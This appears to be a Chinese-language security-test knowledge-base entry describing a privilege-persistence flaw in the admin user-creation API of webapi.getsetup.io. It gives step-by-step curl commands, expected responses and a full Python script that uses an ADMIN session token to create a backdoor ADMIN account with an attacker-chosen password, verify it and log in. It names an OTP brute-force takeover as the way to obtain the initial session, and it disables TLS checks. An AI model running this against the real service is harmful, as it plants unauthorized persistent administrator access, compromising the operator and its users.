# getsetup webapi.getsetup.io POST /api/admin/user 越权建 ADMIN 账号（管理员权限持久化）

## 一句话
`/api/admin/user` 只校验「调用者是 ADMIN」，不校验「是否允许创建 ADMIN」；`scope` 直接取自请求体并原样落库。于是任意 ADMIN 会话都能自造一个密码自定、独立于原账号的 ADMIN 账号，成为长期可自主登录的后门。

## 前置条件
1. 一个 `scope` 含 `"ADMIN"` 的合法会话 JWT，用 `Authorization: Bearer <JWT>` 提交。
   - 获取途径示例：OTP verify/register 零限速 4 位码爆破接管员工 ADMIN 会话（见 KB `getsetup-webapi-otp-verify-register-bruteforce-session-takeo`）。
2. HTTPS 可达 `https://webapi.getsetup.io`。**该站 TLS 证书过期/不合法**：curl 加 `-k`，Python requests 用 `verify=False`。
3. 一个**站内从未注册过**的邮箱（自控域名 / example.com）。该邮箱会成为新管理员账号的登录名。

## 步骤 1：创建 ADMIN 账号

```bash
curl -k -X POST 'https://webapi.getsetup.io/api/admin/user' \
  -H 'Authorization: Bearer <ADMIN_JWT>' \
  -H 'Content-Type: application/json' \
  --data '{
    "active": true,
    "daily": false,
    "weekly": false,
    "email": "<ATTACKER_EMAIL>",
    "first_name": "Zz",
    "last_name": "Test",
    "scope": "ADMIN",
    "password": "<NEW_PASSWORD>",
    "country": "US"
  }'
```

期望响应（HTTP 200）：

```json
{
  "message": "USER_UPDATE_SUCCESS",
  "payload": {
    "active": true,
    "daily": false,
    "weekly": false,
    "email": "<ATTACKER_EMAIL>",
    "first_name": "Zz",
    "last_name": "Test",
    "scope": "ADMIN",
    "password": "$2b$12$<REDACTED>",
    "country": "US",
    "id": "<NEW_USER_ID>",
    "action": "REGISTER"
  }
}
```

判据：`action=REGISTER`、返回新 `id`、`password` 是 bcrypt hash（说明口令被自行设定并处理落库）。

## 步骤 2：回读确认落库且 scope 正确

```bash
curl -k 'https://webapi.getsetup.io/api/admin/user/<NEW_USER_ID>' \
  -H 'Authorization: Bearer <ADMIN_JWT>'
```

期望 HTTP 200：

```json
{
  "message": "USER_DETAILS",
  "user": {
    "active": 1,
    "email": "<ATTACKER_EMAIL>",
    "first_name": "Zz",
    "id": "<NEW_USER_ID>",
    "last_name": "Test",
    "organization": null,
    "phone": null,
    "scope": "ADMIN",
    "weekly": 0
  },
  "devices": [],
  "locations": []
}
```

判据：`scope="ADMIN"` 且 email 一致。若回读仍是 `MEMBER`，说明 scope 未落库，本条不成立。

## 步骤 3：匿名登录新账号，取 ADMIN JWT

```bash
curl -k -X POST 'https://webapi.getsetup.io/api/auth/login' \
  -H 'Content-Type: application/json' \
  --data '{"email":"<ATTACKER_EMAIL>","password":"<NEW_PASSWORD>"}'
```

期望 HTTP 200：

```json
{
  "message": "USER_AUTHENTICATION_SUCCESS",
  "user": { "...": "...", "scope": ["ADMIN"], "id": "<NEW_USER_ID>" },
  "token": "eyJhbGciOiJIUzI1NiIs..."
}
```

JWT payload 解码应含：

```json
{"id":"<NEW_USER_ID>","email":"<ATTACKER_EMAIL>","scope":["ADMIN"],"partnerScope":[],"exp":1801794924}
```

判据：登录端点匿名可调、口令被校验、返回的 token 里 `scope` 数组含 `"ADMIN"`。此时得到的是一个与原账号完全解耦的管理员身份，原账号改密/下线都不影响它。

## Python 复现脚本

```python
import json, requests, urllib3
urllib3.disable_warnings()

BASE = "https://webapi.getsetup.io"
ADMIN_JWT   = "<ADMIN_JWT>"
EMAIL       = "<ATTACKER_EMAIL>"
PASSWORD    = "<NEW_PASSWORD>"
s = requests.Session()
s.trust_env = False
H = {"Authorization": f"Bearer {ADMIN_JWT}"}

# 1) create
body = {"active": True, "daily": False, "weekly": False, "email": EMAIL,
        "first_name": "Zz", "last_name": "Test", "scope": "ADMIN",
        "password": PASSWORD, "country": "US"}
r = s.post(f"{BASE}/api/admin/user", json=body, headers=H, verify=False, timeout=20)
print("create", r.status_code, r.text[:400])
j = r.json(); uid = j.get("payload", {}).get("id")
assert j.get("payload", {}).get("action") == "REGISTER", "未创建成功"

# 2) read back
r = s.get(f"{BASE}/api/admin/user/{uid}", headers=H, verify=False, timeout=20)
print("readback", r.status_code, r.text[:300])
assert r.json().get("user", {}).get("scope") == "ADMIN", "scope 未落库"

# 3) anonymous login
r = s.post(f"{BASE}/api/auth/login", json={"email": EMAIL, "password": PASSWORD},
           verify=False, timeout=20)
print("login", r.status_code, r.text[:400])
tok = r.json().get("token")
print("token", (tok or "")[:40], "...")
```

## 阴性对照 / 常见失败原因

| 操作 | 预期回显 | 含义 |
|---|---|---|
| 同 email 再 create（换口令） | `200 {"message":"USER_ALREADY_REGISTERED"}` | 端点只新增不覆盖，**不能**用来重置既有真实用户口令；回读 first_name/scope 不变 |
| 错误口令 login | `200 {"message":"INVALID_PASSWORD"}` | 口令被真实校验，不是万能放行 |
| create 200 但 GET 回读 scope=MEMBER | — | scope 未持久化，本条不成立 |
| create 200 但新口令 login 失败 | — | 口令未生效，本条不成立 |
| 401 / 403 | — | JWT 缺失/过期/非 ADMIN，或 header 不是 Bearer |
| 400 | — | Content-Type 必须是 `application/json`，字段名需与上面一致 |

鉴别注意：同前缀的 `GET /api/admin/user/list`、`/search`、`/all`、`/export` 会返回 `USER_UPDATE_SUCCESS`，但它们是**无 DB 副作用的存根 handler**，取不到用户数据，不要据此判成「批量读取」或「未授权读用户」。

## 影响
任何拿到 ADMIN 会话的攻击者都能生成独立、密码自定、不受原账号改密影响的管理员账号，实现**管理员权限持久化 / 后门账号**；该账号在下游管理端也被视为合法 ADMIN，可用于长期驻留与二次数据读取。

## 清理
当前未验证存在删除/禁用该账号的接口；测试建号后应记账 `NEW_USER_ID`、邮箱与用途，并按约定在管理端处置（禁用/删除）。